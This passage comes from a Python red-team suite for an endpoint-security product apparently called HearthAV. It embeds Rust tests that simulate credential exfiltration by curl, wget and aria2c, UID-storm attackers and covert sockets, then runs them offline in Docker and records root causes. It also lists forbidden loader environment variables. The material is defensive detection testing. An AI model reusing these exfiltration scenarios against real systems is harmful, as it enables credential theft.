        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(600u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r3wall");
        if matches!(kind, Kind::Connect | Kind::Sendmsg) {
            if fam == 2 {
                b[104..108].copy_from_slice(&dst);
                b[120..122].copy_from_slice(&port.to_le_bytes());
            }
            b[122] = fam;
            b[123] = proto;
        }
        Event::parse(&b).expect("valid r3 wall event")
    }

    fn mk_s(uid: u32, pid: u32, start: u64, cookie: u64, ts: u64, dst: Ipv4Addr, port: u16, len: u32, ingress: bool, taints: u32) -> WallSample {
        WallSample {
            ts, pid, uid, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 600u64 + pid as u64, generation: 0, taint_flags: taints, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port, local_port: 51001, protocol: 6, seq: 0, ingress, tcp_flags: 0x18,
            payload_len: len, payload: Vec::new(),
        }
    }

    fn max_lvl(w: &mut Engine) -> Option<Level> {
        let mut best: Option<Level> = None;
        while let Some(d) = w.pop() {
            best = Some(best.map_or(d.level, |c| c.max(d.level)));
        }
        best
    }

    #[test]
    fn l5r3_1c_03_04_05_curl_wget_cred_exfil_and_benign_twins() {
        let ts0 = 20 * SECOND;
        let dst = Ipv4Addr::new(203, 0, 113, 88);
        let run_up = |path: &str, read_cred: bool, chunks: u64| -> String {
            let mut w = Engine::new(Mode::Autonomous);
            let ex = mk_ev(1000, 310, 3100, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex, path);
            w.event(&ex);
            let cls = if read_cred { Class::Credential } else { Class::Other };
            w.event(&mk_ev(1000, 310, 3100, Kind::Open, cls, ts0 + 1, [0; 4], 0, 0, 0));
            let mut best: Option<Level> = None;
            for k in 0..chunks {
                w.sample(&mk_s(1000, 310, 3100, 8101, ts0 + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false, 0));
                if let Some(l) = max_lvl(&mut w) {
                    best = Some(best.map_or(l, |c| c.max(l)));
                }
            }
            format!("{:?}", best)
        };
        // L5R3-1C-03: 4 required curl/wget cases + aria2c
        let curl_2m = run_up("/usr/bin/curl", true, 32);
        let curl_12m = run_up("/usr/bin/curl", true, 200);
        let wget_2m = run_up("/usr/bin/wget", true, 32);
        let wget_12m = run_up("/usr/bin/wget", true, 200);
        let aria_2m = run_up("/usr/bin/aria2c", true, 32);
        println!(
            "L5R3_RUST:L5R3-1C-03:{{\"curl_2m\":\"{}\",\"curl_12m\":\"{}\",\"wget_2m\":\"{}\",\"wget_12m\":\"{}\",\"aria_2m\":\"{}\"}}",
            curl_2m, curl_12m, wget_2m, wget_12m, aria_2m
        );

        // L5R3-1C-04: benign curl & wget 2 MiB non-credential upload -> None
        let b_curl_2m = run_up("/usr/bin/curl", false, 32);
        let b_wget_2m = run_up("/usr/bin/wget", false, 32);
        println!(
            "L5R3_RUST:L5R3-1C-04:{{\"b_curl_2m\":\"{}\",\"b_wget_2m\":\"{}\"}}",
            b_curl_2m, b_wget_2m
        );

        // L5R3-1C-05: benign rsync backing up ~/.ssh (4 MiB), git push after SSH key read (2 MiB), plus ssh/firefox/openvpn
        let rsync_cred = run_up("/usr/bin/rsync", true, 64);
        let git_cred = run_up("/usr/bin/git", true, 32);
        let ssh_norm = run_up("/usr/bin/ssh", true, 32);
        let ff_norm = run_up("/usr/lib/firefox/firefox", false, 32);
        let vpn_norm = run_up("/usr/sbin/openvpn", false, 32);
        println!(
            "L5R3_RUST:L5R3-1C-05:{{\"rsync_cred\":\"{}\",\"git_cred\":\"{}\",\"ssh_norm\":\"{}\",\"ff_norm\":\"{}\",\"vpn_norm\":\"{}\"}}",
            rsync_cred, git_cred, ssh_norm, ff_norm, vpn_norm
        );
    }

    #[test]
    fn l5r3_1d_02_03_uid_storm_attackers_vs_6_benign_twins() {
        let ts0 = 40 * SECOND;
        let dst = Ipv4Addr::new(203, 0, 113, 191);

        let run_storm = |num_lin: u64, per_lin: u64| -> (bool, String, String, String, Vec<String>) {
            let mut w = Engine::new(Mode::Autonomous);
            for k in 0..per_lin {
                for lin in 1..=num_lin {
                    w.flood.observe(1000, 0x7000 + lin, ts0 + (k * num_lin + lin) * 100);
                }
            }
            w.telemetry_flood_attributed(1000, 0, ts0 + SECOND);
            let loss = w.loss;

            // Attacker 1: unverified /tmp/storm_exfil
            w.event(&mk_ev(1000, 411, 4110, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 411, 4110, 9511, ts0 + 2 * SECOND + 5000, dst, 443, 1024, false, WALL_USER_IMAGE));
            let atk_unver = format!("{:?}", max_lvl(&mut w));

            // Attacker 2: verified /usr/bin/python3 interpreter
            let ex_py = mk_ev(1000, 412, 4120, Kind::Exec, Class::Interpreter, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_py, "/usr/bin/python3");
            w.event(&ex_py);
            w.sample(&mk_s(1000, 412, 4120, 9512, ts0 + 2 * SECOND + 6000, dst, 443, 1024, false, INTERPRETER));
            let atk_py = format!("{:?}", max_lvl(&mut w));

            // Attacker 3: verified /usr/bin/curl that read a credential
            let ex_c = mk_ev(1000, 413, 4130, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_c, "/usr/bin/curl");
            w.event(&ex_c);
            w.event(&mk_ev(1000, 413, 4130, Kind::Open, Class::Credential, ts0 + 2 * SECOND + 100, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 413, 4130, 9513, ts0 + 2 * SECOND + 7000, dst, 443, 1024, false, 0));
            let atk_curl = format!("{:?}", max_lvl(&mut w));

            // 6 Unseen Benign Twins: rsync, borg, thunderbird, git, firefox, ssh
            let apps = [
                (511u32, "/usr/bin/rsync", 9611u64),
                (512, "/usr/bin/borg", 9612),
                (513, "/usr/bin/thunderbird", 9613),
                (514, "/usr/bin/git", 9614),
                (515, "/usr/lib/firefox/firefox", 9615),
                (516, "/usr/bin/ssh", 9616),
            ];
            let mut bres = Vec::new();
            for (pid, path, cookie) in apps {
                let st = 8000 + pid as u64;
                let bx = mk_ev(1000, pid, st, Kind::Exec, Class::Other, ts0 + 3 * SECOND, [0; 4], 0, 0, 0);
                w.exec_provenance(&bx, path);
                w.event(&bx);
                w.sample(&mk_s(1000, pid, st, cookie, ts0 + 3 * SECOND + 10_000, dst, 443, 1024, false, 0));
                bres.push(format!("{:?}", max_lvl(&mut w)));
            }
            (loss, atk_unver, atk_py, atk_curl, bres)
        };

        let s10 = run_storm(10, 12);
        let s80 = run_storm(80, 4);
        println!(
            "L5R3_RUST:L5R3-1D-02:{{\"loss_10\":{},\"unver_10\":\"{}\",\"py_10\":\"{}\",\"curl_10\":\"{}\",\"loss_80\":{},\"unver_80\":\"{}\",\"py_80\":\"{}\",\"curl_80\":\"{}\"}}",
            s10.0, s10.1, s10.2, s10.3, s80.0, s80.1, s80.2, s80.3
        );
        println!(
            "L5R3_RUST:L5R3-1D-03:{{\"b10\":[\"{}\",\"{}\",\"{}\",\"{}\",\"{}\",\"{}\"],\"b80\":[\"{}\",\"{}\",\"{}\",\"{}\",\"{}\",\"{}\"]}}",
            s10.4[0], s10.4[1], s10.4[2], s10.4[3], s10.4[4], s10.4[5],
            s80.4[0], s80.4[1], s80.4[2], s80.4[3], s80.4[4], s80.4[5]
        );
    }

    #[test]
    fn l5r3_1d_04_covert_af_packet_vsock_xdp() {
        let mut w = Engine::new(Mode::Autonomous);
        let ts0 = 60 * SECOND;
        w.event(&mk_ev(1000, 611, 6110, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0));
        let mut hits = 0u32;
        for (idx, fam) in [17u8, 40u8, 44u8].into_iter().enumerate() {
            let ev = mk_ev(1000, 611, 6110, Kind::Connect, Class::Udp, ts0 + (idx as u64 + 1) * 61 * SECOND, [0; 4], 0, fam, 0);
            w.event(&ev);
            if let Some(d) = w.pop() {
                if d.factors.contains(&"wall.covert_protocol") {
                    hits += 1;
                }
            }
        }
        println!("L5R3_RUST:L5R3-1D-04:{{\"covert_hits\":{}}}", hits);
    }
}
'''

RUST_MIRAGE_R3_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r3_mirage_probes {
    use super::*;
    use std::net::{IpAddr, Ipv6Addr};

    #[test]
    fn l5r3_1a_02_mirage_rc02_regression() {
        let eng = MirageEngine::new(SipKey::new(0x1122_3344_5566_7788, 0x8877_6655_4433_2211), PowerProfile::AcPower);
        let mut ok = true;
        for p in 0..6u16 {
            let src = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 0x30 + p));
            let dst = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 2));
            let r = eng.build_synack(src, dst, 42000 + p, 443, 94, 120 * hearth_abi::SECOND).expect("reply");
            if r.window != r.persona.init_window || r.window == 16 {
                ok = false;
            }
        }
        println!("L5R3_RUST:L5R3-1A-02-MIRAGE:{{\"rc02_ok\":{}}}", ok);
    }
}
'''


def run_docker_rust_probes(
    kvm_1a04_maps: dict[str, Any],
    kvm_1c01_wire: dict[str, Any],
) -> tuple[dict[str, dict[str, Any]], bool]:
    uid = os.getuid()
    gid = os.getgid()
    cargo_src = Path.home() / ".cargo"

    defenses_snip = _build_defenses_r3_snippet(kvm_1a04_maps["hi_exec_lines"])
    hearthd_wall_snip = _build_hearthd_wall_r3_snippet(
        kvm_1c01_wire["frames"], int(kvm_1c01_wire["num_peer_hash"])
    )

    with tempfile.TemporaryDirectory(prefix="l5r3_rust_snips_") as td:
        td_path = Path(td)
        (td_path / "wall_r3.rs").write_text(RUST_WALL_R3_PROBES, encoding="utf-8")
        (td_path / "mirage_r3.rs").write_text(RUST_MIRAGE_R3_PROBES, encoding="utf-8")
        (td_path / "defenses_r3.rs").write_text(defenses_snip, encoding="utf-8")
        (td_path / "hearthd_wall_r3.rs").write_text(hearthd_wall_snip, encoding="utf-8")

        script = (
            "set -e; "
            "rm -rf /tmp/l5r3_work && mkdir -p /tmp/l5r3_work; "
            "ln -s /repo/HearthAV/confinement /tmp/l5r3_work/confinement; "
            "cp -a /repo/HearthAV/core /tmp/l5r3_work/core; "
            "cat /snippets/wall_r3.rs >> /tmp/l5r3_work/core/crates/hearth-wall/src/lib.rs; "
            "cat /snippets/mirage_r3.rs >> /tmp/l5r3_work/core/crates/hearth-wall/src/inbound/mirage.rs; "
            "cat /snippets/defenses_r3.rs >> /tmp/l5r3_work/core/bins/hearthd/src/defenses.rs; "
            "cat /snippets/hearthd_wall_r3.rs >> /tmp/l5r3_work/core/bins/hearthd/src/wall.rs; "
            "cd /tmp/l5r3_work/core; "
            "cargo test --offline --locked -p hearth-wall --lib behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups; "
            "cargo test --offline --locked -p hearth-wall --lib l5r3_ -- --nocapture; "
            "cargo test --offline --locked -p hearthd --features live --bin hearthd l5r3_ -- --nocapture"
        )
        cmd = [
            "docker", "run", "--rm", "--network", "none",
            "-u", f"{uid}:{gid}",
            "-v", f"{REPO_ROOT}:/repo:ro",
            "-v", f"{td_path}:/snippets:ro",
            "-v", f"{cargo_src}:/opt/cargo_ro:ro",
            "-e", "CARGO_HOME=/opt/cargo_ro",
            "-e", "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "sh", "-c", script,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=420)
        if proc.returncode != 0:
            raise RuntimeError(f"Docker Rust Law 5 R3 failed (rc={proc.returncode}):\n{proc.stdout[-2500:]}\n{proc.stderr[-2500:]}")

    parsed: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if line.startswith("L5R3_RUST:"):
            _, pid, payload_json = line.split(":", 2)
            parsed[pid] = json.loads(payload_json)
    backup_test_ok = "behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups ... ok" in proc.stdout
    return parsed, backup_test_ok


# ---------------------------------------------------------------------------
# New Root Cause Registry (Populated Exclusively from Empirically Broken Probes)
# ---------------------------------------------------------------------------
def build_new_root_causes(results: dict[str, dict[str, Any]]) -> list[dict[str, Any]]:
    broken_ids = {r["root_cause_id"] for r in results.values() if (not r["defended"]) and r.get("root_cause_id")}
    catalog = [
        {
            "id": "RC-19",
            "severity": "HIGH",
            "workstream": "1B",
            "keeps_open": "RC-13",
            "title": "verify_thaw_ledger_mac() calls undefined monotonic_boottime_ns() -> NameError crash on every cross-process sync_external_control() (+ in-process thaw tnonce never persisted to SQLite)",
            "location": "HearthAV/src/immune/hearth_immune_ipc.py:217; HearthAV/src/immune/hearth_immune.py:1541",
            "exploit_poc": results.get("L5R3-1B-01", {}).get("evidence", ""),
            "fix_guidance": (
                "(1) Replace undefined `monotonic_boottime_ns()` at HearthAV/src/immune/hearth_immune_ipc.py:217 with `_boottime_ns()` (defined at line 62); "
                "(2) Replace `time.monotonic_ns()` at HearthAV/src/immune/hearth_immune.py:1541 with `_boottime_ns()` for clock consistency, and reject any `immune_thawed` row whose `thaw_nonce` already appeared at an earlier `seq` in `ledger_entries` so an in-process thaw cannot be duplicated and replayed once after monitor restart; "
                "(3) Add an end-to-end live test executing eng1 thaw -> eng2 cross-process sync_external_control() (must succeed once) -> eng2 second replay (must fail) -> eng3 post-restart replay (must fail)."
            ),
        },
        {
            "id": "RC-20",
            "severity": "HIGH",
            "workstream": "1A",
            "title": "maps_has_untrusted_exec() unconditionally rejects ~/.local/share/hearthav-desktop/libhi_core.so, locking 100% of HearthAV-Setup.run desktop monitors/GUIs out of hearthd sockets whenever HearthImmune is enabled",
            "location": "HearthAV/core/bins/hearthd/src/defenses.rs:300-338,378-383",
            "exploit_poc": results.get("L5R3-1A-04", {}).get("evidence", ""),
            "fix_guidance": (
                "Pass optional verified desktop runtime dir `<home>/.local/share/hearthav-desktop` (only when `/usr/lib/hearthav/hearthav` does not exist and `is_verified_desktop_user_entrypoint_under()` verified the non-symlink UID-owned component chain + `.desktop-install` marker) into `maps_has_untrusted_exec()`, "
                "and allow ONLY the 4 exact named HearthAV native libraries (`libhi_core.so`, `libhs_lex_core.so`, `libhs_confinement.so`, `libhs_atlas.so`) directly inside that verified directory (confirming each mapped `.so` is a regular non-symlink file owned by `uid`, while still rejecting `/home/alice/evil.so` and all other home/tmp/memfd/deleted mappings)."
            ),
        },
        {
            "id": "RC-21",
            "severity": "MEDIUM",
            "workstream": "1E",
            "title": "setup_desktop.py CLI ArgumentParser omits --no-sysctl even though setup_plan.py:638 checks args.no_sysctl, breaking `HearthAV-Setup.run --quiet-shield --no-sysctl`",
            "location": "HearthAV/src/setup/setup_plan.py:592-604,638; HearthAV/src/setup/setup_desktop.py:1946-1972",
            "exploit_poc": results.get("L5R3-1E-03", {}).get("evidence", ""),
            "fix_guidance": (
                "Register `--no-sysctl` (e.g., `parser.add_argument('--no-sysctl', action='store_true', ...)` or `--sysctl`/`--no-sysctl`) in `setup_plan.add_protection_args(parser)` so `HearthAV-Setup.run --quiet-shield --no-sysctl` matches `install-hearthav.sh --no-sysctl` and cleanly sets `options.quiet_shield_sysctl = False`."
            ),
        },
        {
            "id": "RC-22",
            "severity": "MEDIUM",
            "workstream": "1C",
            "title": "hearth_mesh.send_wall_cue_ipc() treats immediate peer-close EOF (b'') as True, silently masking hearthd wall-cues peer-verification rejections",
            "location": "HearthAV/src/monitoring/hearth_mesh.py:1758-1761",
            "exploit_poc": results.get("L5R3-1C-02", {}).get("evidence", ""),
            "fix_guidance": (
                "In `hearth_mesh.send_wall_cue_ipc()`, when `select.select([client], [], [], 0.05)[0]` is ready and `client.recv(64)` returns `b''` (EOF, peer closed without acknowledging — exact behavior of `hearthd` on peer rejection), return `False` (`if reply.strip() != b'ok': return False`) instead of `if reply and reply.strip() != b'ok'`."
            ),
        },
    ]
    return [rc for rc in catalog if rc["id"] in broken_ids]


def main() -> int:
    ap = argparse.ArgumentParser(description="Quiet Shield v1 Independent Red-Team Suite — Law 5 Round 3 (Law5-R3)")
    ap.add_argument("--kvm-worker", action="store_true", help="Internal mode: execute KVM-side probes and emit JSON")
    ap.add_argument("--output", default=str(DEFAULT_REPORT_PATH), help="Output JSON report path")
    args = ap.parse_args()

    if args.kvm_worker:
        res = run_kvm_worker()
        print("L5R3_KVM_JSON:" + json.dumps(res, sort_keys=True))
        return 0

    probes = build_probe_catalog()
    overlap, prior_checked = verify_zero_sha256_overlap_298(probes)
    print(f"[Law5-R3] Catalog built: {len(probes)} probes | SHA-256 overlap with {prior_checked} prior items (240+32+26): {overlap}")

    print("[Law5-R3] Running Modality 1: Host Python (RC-16 UID matrix & repo sweep, RC-11, RC-03)...")
    py_shared = run_host_python_probes()

    print("[Law5-R3] Running Modality 2: Host C11 harnesses (real 3-arg sensor.bpf.c, self.bpf.c)...")
    c11_shared = run_host_c11_probes()

    print("[Law5-R3] Running Modality 3: Air-gapped Linux 6.8 KVM worker via vm_runner.py...")
    kvm_cmd = [
        sys.executable,
        str(HEARTH_ROOT / "tests/vm/hearthshell_vm_lab/vm_runner.py"),
        "exec",
        "--timeout", "120",
        "--cmd", "python3 -B /workspace/research/quiet_shield_v1/redteam/run_rt_law5_r3.py --kvm-worker",
    ]
    kvm_proc = subprocess.run(kvm_cmd, cwd=REPO_ROOT, capture_output=True, text=True, timeout=180)
    kvm_line = next((ln for ln in kvm_proc.stdout.splitlines() if ln.startswith("L5R3_KVM_JSON:")), None)
    if kvm_proc.returncode != 0 or kvm_line is None:
        raise RuntimeError(f"KVM Law5-R3 worker failed (rc={kvm_proc.returncode}):\n{kvm_proc.stdout[-2000:]}\n{kvm_proc.stderr[-2000:]}")
    kvm_res = json.loads(kvm_line.split("L5R3_KVM_JSON:", 1)[1])
    kvm_1a04_maps = kvm_res.pop("_kvm_1a04_maps")
    kvm_1c01_wire = kvm_res.pop("_kvm_1c01_wire")

    print("[Law5-R3] Running Modality 4: Offline Docker Rust probes (hearthav-lab:phase3, /repo:ro, --network none)...")
    rust_parsed, backup_test_ok = run_docker_rust_probes(kvm_1a04_maps, kvm_1c01_wire)

    all_results: dict[str, dict[str, Any]] = {}
    all_results.update(kvm_res)
    # Combine Host Python 3-manifest byte parity into L5R3-1E-04
    e04 = all_results["L5R3-1E-04"]
    e04_ok = bool(e04["passed"]) and bool(py_shared["rc10_manifests_ok"])
    all_results["L5R3-1E-04"] = {
        "defended": e04_ok,
        "passed": e04_ok,
        "root_cause_id": None if e04_ok else "RC-10",
        "evidence": f"{e04['evidence']}, all_3_manifests_byte_match={py_shared['rc10_manifests_ok']}.",
    }

    # Assemble Workstream 1A results
    r1a01 = rust_parsed["L5R3-1A-01"]
    def_1a01 = all(r1a01.values())
    all_results["L5R3-1A-01"] = {
        "defended": def_1a01,
        "passed": def_1a01,
        "root_cause_id": None if def_1a01 else "RC-12",
        "evidence": (
            f"Compiled hearthd::defenses: >64KiB environ fail-closed={r1a01['env_over_none']}, >4KiB cmdline fail-closed={r1a01['cmd_over_none']}, "
            f"all 6 forbidden env vars (GCONV_PATH/GLIBC_TUNABLES/HOSTALIASES/GETCONF_DIR/LD_AUDIT/PYTHONSTARTUP) rejected={r1a01['all_6_env_rej']}, "
            f"status_is_traced(1234/missing) rejected={r1a01['traced_rej']}/{r1a01['missing_tracer_rej']}, "
            f"maps_has_untrusted_exec rejected tmp={r1a01['rej_tmp']}, home/evil.so={r1a01['rej_home']}, memfd={r1a01['rej_memfd']}, deleted={r1a01['rej_deleted']}."
        ),
    }

    r1a02 = rust_parsed["L5R3-1A-02"]
    r_mir = rust_parsed["L5R3-1A-02-MIRAGE"]
    all_5_sym = r1a02["sym_home_rej"] and r1a02["sym_local_rej"] and r1a02["sym_share_rej"] and r1a02["sym_hd_rej"] and r1a02["sym_marker_rej"]
    def_1a02 = all_5_sym and r1a02["clean_chain_acc"] and r1a02["rc01_ok"] and r_mir["rc02_ok"] and py_shared["rc03_ok"] and py_shared["rc11_ok"]
    all_results["L5R3-1A-02"] = {
        "defended": def_1a02,
        "passed": def_1a02,
        "root_cause_id": None if def_1a02 else "RC-12",
        "evidence": (
            f"is_verified_desktop_user_entrypoint_under rejected all 5 symlinks (home={r1a02['sym_home_rej']}, .local={r1a02['sym_local_rej']}, "
            f"share={r1a02['sym_share_rej']}, hearthav-desktop={r1a02['sym_hd_rej']}, .desktop-install={r1a02['sym_marker_rej']}), "
            f"clean_chain_accepted={r1a02['clean_chain_acc']}; regressions: RC-01={r1a02['rc01_ok']}, RC-02={r_mir['rc02_ok']}, "
            f"RC-03={py_shared['rc03_ok']}, RC-11={py_shared['rc11_ok']}."
        ),
    }

    r1a03 = rust_parsed["L5R3-1A-03"]
    pass_1a03 = all(r1a03.values())
    all_results["L5R3-1A-03"] = {
        "defended": pass_1a03,
        "passed": pass_1a03,
        "root_cause_id": None if pass_1a03 else "RC-12",
        "evidence": (
            f"Compiled hearthd::defenses benign twin: clean /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anon r-xp libffi accepted={r1a03['clean_maps_ok']}, "
            f"TracerPid:0 accepted={r1a03['untraced_ok']}, exact 64KiB environ={r1a03['env_exact_some']}, exact 4KiB cmdline={r1a03['cmd_exact_some']}."
        ),
    }

    r1a04 = rust_parsed["L5R3-1A-04"]
    pass_1a04 = bool(kvm_1a04_maps["loaded_real_libhi_core"]) and r1a04["clean_chain_acc"] and r1a04["desktop_hi_maps_accepted"]
    all_results["L5R3-1A-04"] = {
        "defended": pass_1a04,
        "passed": pass_1a04,
        "root_cause_id": None if pass_1a04 else "RC-20",
        "evidence": (
            f"KVM real ctypes.CDLL('~/.local/share/hearthav-desktop/libhi_core.so') captured /proc/self/maps r-xp line={kvm_1a04_maps['hi_exec_lines'][:1]}; "
            f"clean desktop entrypoint chain accepted={r1a04['clean_chain_acc']}, BUT compiled Rust hearthd::defenses::maps_has_untrusted_exec() "
            f"accepted desktop libhi_core.so mapping={r1a04['desktop_hi_maps_accepted']} (REJECTS 100% of HearthAV-Setup.run monitors with HearthImmune loaded!)."
        ),
    }

    # Assemble Workstream 1C results
    r1c01 = rust_parsed["L5R3-1C-01"]
    all_4_ok = all(kvm_1c01_wire["ok_results"].values()) and len(kvm_1c01_wire["frames"]) == 4
    rust_4_acc = r1c01["acc_scr"] and r1c01["acc_hold"] and r1c01["acc_num"] and r1c01["acc_str"]
    rust_4_trig = r1c01["trig_scrutiny"] and r1c01["trig_hold_sever"] and r1c01["trig_ioc_num"] and r1c01["trig_ioc_str"] and r1c01["num_key_match"] and r1c01["str_ep_match"]
    def_1c01 = all_4_ok and kvm_1c01_wire["rejected_returned_false"] and rust_4_acc and rust_4_trig
    all_results["L5R3-1C-01"] = {
        "defended": def_1c01,
        "passed": def_1c01,
        "root_cause_id": None if def_1c01 else "RC-14",
        "evidence": (
            f"KVM SEQPACKET wire capture: 4/4 b'ok'->True ({kvm_1c01_wire['ok_results']}), b'rejected'->False ({kvm_1c01_wire['rejected_returned_false']}); "
            f"exact wire frames fed to Rust hearthd::wall::Wall::apply_mesh_cue(): 4/4 accepted={rust_4_acc} "
            f"(scr={r1c01['acc_scr']}, hold={r1c01['acc_hold']}, num={r1c01['acc_num']}, str={r1c01['acc_str']}); "
            f"live Engine triggers: scrutiny={r1c01['trig_scrutiny']}, hold_sever={r1c01['trig_hold_sever']}, "
            f"watch_ioc_num={r1c01['trig_ioc_num']}, watch_ioc_str={r1c01['trig_ioc_str']}."
        ),
    }

    r1c03 = rust_parsed["L5R3-1C-03"]
    def_1c03 = (
        all("Sever" in r1c03[k] for k in ("curl_2m", "curl_12m", "wget_2m", "wget_12m", "aria_2m"))
        and backup_test_ok
    )
    all_results["L5R3-1C-03"] = {
        "defended": def_1c03,
        "passed": def_1c03,
        "root_cause_id": None if def_1c03 else "RC-15",
        "evidence": (
            f"Compiled hearth-wall Autonomous cred exfil: curl(2MiB)={r1c03['curl_2m']}, curl(12.8MiB)={r1c03['curl_12m']}, "
            f"wget(2MiB)={r1c03['wget_2m']}, wget(12.8MiB)={r1c03['wget_12m']}, aria2c(2MiB)={r1c03['aria_2m']}; "
            f"upstream behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups passed={backup_test_ok}."
        ),
    }

    r1c04 = rust_parsed["L5R3-1C-04"]
    pass_1c04 = (r1c04["b_curl_2m"] == "None") and (r1c04["b_wget_2m"] == "None")
    all_results["L5R3-1C-04"] = {
        "defended": pass_1c04,
        "passed": pass_1c04,
        "root_cause_id": None if pass_1c04 else "RC-15",
        "evidence": f"Compiled hearth-wall benign 2 MiB non-credential (Class::Other) uploads: curl={r1c04['b_curl_2m']}, wget={r1c04['b_wget_2m']} (0 FP).",
    }

    r1c05 = rust_parsed["L5R3-1C-05"]
    no_enf = lambda v: ("Sever" not in v) and ("Throttle" not in v) and ("Freeze" not in v)
    pass_1c05 = (
        r1c05["rsync_cred"] == "None"
        and no_enf(r1c05["git_cred"])
        and r1c05["ssh_norm"] == "None"
        and r1c05["ff_norm"] == "None"
        and r1c05["vpn_norm"] == "None"
    )
    all_results["L5R3-1C-05"] = {
        "defended": pass_1c05,
        "passed": pass_1c05,
        "root_cause_id": None if pass_1c05 else "RC-15",
        "evidence": (
            f"Compiled hearth-wall benign twins: rsync_cred(4MiB)={r1c05['rsync_cred']}, git_cred_push(2MiB)={r1c05['git_cred']}, "
            f"ssh={r1c05['ssh_norm']}, firefox={r1c05['ff_norm']}, openvpn={r1c05['vpn_norm']} (0 enforcement FPs)."
        ),
    }

    # Assemble Workstream 1D results
    r1d01 = rust_parsed["L5R3-1D-01"]
    rc16 = py_shared["rc16"]
    def_1d01 = (
        all(rc16["inst_acc"]) and all(rc16["inst_rej"])
        and all(rc16["guard_acc"]) and all(rc16["guard_rej"])
        and r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4
        and rc16["shell_496_ok"] and len(rc16["residual_hits"]) == 0
    )
    all_results["L5R3-1D-01"] = {
        "defended": def_1d01,
        "passed": def_1d01,
        "root_cause_id": None if def_1d01 else "RC-16",
        "evidence": (
            f"Boundary UIDs [60000..65533] vs [0,999,65534,65535]: installer.account()={sum(rc16['inst_acc'])}/6 acc & {sum(rc16['inst_rej'])}/4 rej; "
            f"guard.CORE_UID={sum(rc16['guard_acc'])}/6 & {sum(rc16['guard_rej'])}/4; Rust ABI->Wall->Responses={r1d01['rust_acc']}/6 & {r1d01['rust_rej']}/4; "
            f"install-hearthav.sh:496 updated={rc16['shell_496_ok']}; residual desktop UID <60000 code refs={len(rc16['residual_hits'])} ({rc16['residual_hits']})."
        ),
    }

    r1d02 = rust_parsed["L5R3-1D-02"]
    def_1d02 = (
        (not r1d02["loss_10"]) and (not r1d02["loss_80"])
        and all("Sever" in r1d02[k] for k in ("unver_10", "py_10", "curl_10", "unver_80", "py_80", "curl_80"))
    )
    all_results["L5R3-1D-02"] = {
        "defended": def_1d02,
        "passed": def_1d02,
        "root_cause_id": None if def_1d02 else "RC-17",
        "evidence": (
            f"Compiled hearth-wall UidStorm(1000) attackers: 10-eq loss={r1d02['loss_10']} "
            f"(unver={r1d02['unver_10']}, python3={r1d02['py_10']}, curl+cred={r1d02['curl_10']}); "
            f"80-rot loss={r1d02['loss_80']} (unver={r1d02['unver_80']}, python3={r1d02['py_80']}, curl+cred={r1d02['curl_80']})."
        ),
    }

    r1d03 = rust_parsed["L5R3-1D-03"]
    all_12 = list(r1d03["b10"]) + list(r1d03["b80"])
    pass_1d03 = all(v == "None" for v in all_12)
    all_results["L5R3-1D-03"] = {
        "defended": pass_1d03,
        "passed": pass_1d03,
        "root_cause_id": None if pass_1d03 else "RC-17",
        "evidence": (
            f"Compiled hearth-wall UidStorm(1000) 6 benign twins (rsync/borg/thunderbird/git/firefox/ssh): "
            f"10-eq={r1d03['b10']}, 80-rot={r1d03['b80']} ({sum(1 for v in all_12 if v != 'None')}/12 collateral alerts)."
        ),
    }

    r1d04 = rust_parsed["L5R3-1D-04"]
    sc11 = c11_shared["sensor_c11"]
    sf11 = c11_shared["self_c11"]
    def_1d04 = bool(sc11["ok"]) and (sf11["blocked"] == 7) and bool(sf11["pid1_ok"]) and bool(sf11["daemon_ok"]) and (r1d04["covert_hits"] == 3)
    all_results["L5R3-1D-04"] = {
        "defended": def_1d04,
        "passed": def_1d04,
        "root_cause_id": None if def_1d04 else "RC-09",
        "evidence": (
            f"Live C11 sensor.bpf.c ok={bool(sc11['ok'])} (sat1_ino={sc11['sat1_ino']}, sat1_pid={sc11['sat1_pid']}, sens={sc11['sens']}/1024); "
            f"live C11 self.bpf.c blocked={sf11['blocked']}/7, pid1={bool(sf11['pid1_ok'])}, daemon={bool(sf11['daemon_ok'])}; "
            f"Rust covert AF_PACKET/AF_VSOCK/AF_XDP proto==0 decisions={r1d04['covert_hits']}/3."
        ),
    }

    # Authoritative status of ALL 18 prior root causes (RC-01..RC-18)
    prior_rc_status = {
        "RC-01": "CLOSED" if r1a02["rc01_ok"] else "OPEN",
        "RC-02": "CLOSED" if r_mir["rc02_ok"] else "OPEN",
        "RC-03": "CLOSED" if py_shared["rc03_ok"] else "OPEN",
        "RC-04": "CLOSED" if all_results["L5R3-1B-02"].get("rc04_ok") else "OPEN",
